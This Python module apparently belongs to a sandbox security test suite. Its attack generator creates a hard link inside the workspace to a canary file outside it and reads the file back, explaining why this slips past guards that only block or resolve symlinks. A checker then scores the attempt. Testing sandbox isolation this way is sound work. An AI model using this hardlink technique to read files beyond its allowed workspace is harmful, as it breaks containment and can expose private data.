"""A4 — Hardlink escape.

Create a HARD link inside the workspace to the out-of-workspace file canary and
read it. Designed specifically to bypass a defense that only blocks symlinks (or
that resolves symlinks with realpath). Breaks:
    "blocking symlinks ends link attacks".

Why a hardlink defeats a symlink-aware guard:
  - A symlink is a pointer; realpath() can follow it and reveal the outside
    target, so a realpath-based guard catches A1.
  - A hardlink is a SECOND real directory entry for the same inode. There is no
    link to "follow" — the in-workspace name IS a genuine file. realpath() on it
    just returns the in-workspace path, so the guard sees nothing suspicious.

Constraint: hardlinks must live on the same filesystem as their target. The
disposable run tree keeps the canary and the workspace under one run_dir (one
fs), so the mechanism demonstrates. Inside a container the canary is outside the
mount, so os.link() fails there — exactly the blocked-by-isolation outcome.

Success = the out-of-workspace file canary token appears in attack output.
"""

from __future__ import annotations

import config
from canaries import AttackContext
from sandbox.base import ExecResult

# Markers around the exfiltrated content so the checker reads the leaked bytes
# and not some incidental echo of the token.
_BEGIN = "<<<A4_LEAK_BEGIN>>>"
_END = "<<<A4_LEAK_END>>>"


def build_attack(ctx: AttackContext) -> str:
    """Return Python source to run inside the sandbox for A4."""
    return f'''
import os

canary = {str(ctx.file_canary_path)!r}
link = os.path.join(os.getcwd(), "hard_link")

try:
    if os.path.lexists(link):
        os.remove(link)
    # Hardlink: a new in-workspace name for the SAME inode as the outside canary.
    # No symbolic indirection — the guard sees a normal in-workspace file.
    os.link(canary, link)
    with open(link, "r") as fh:
        data = fh.read()
    print({_BEGIN!r})
    print(data, end="")
    print({_END!r})
except Exception as e:
    print("A4_ERROR:", type(e).__name__, e)
'''


def check_success(ctx: AttackContext, result: ExecResult) -> str:
    """Classify A4: SUCCESS if the file canary token was read through the link."""
    out = result.combined_output
    token = ctx.file_canary_token
    if _BEGIN in out and token in out:
        return config.SUCCESS
    if token in out:
        return config.PARTIAL
    return config.BLOCKED
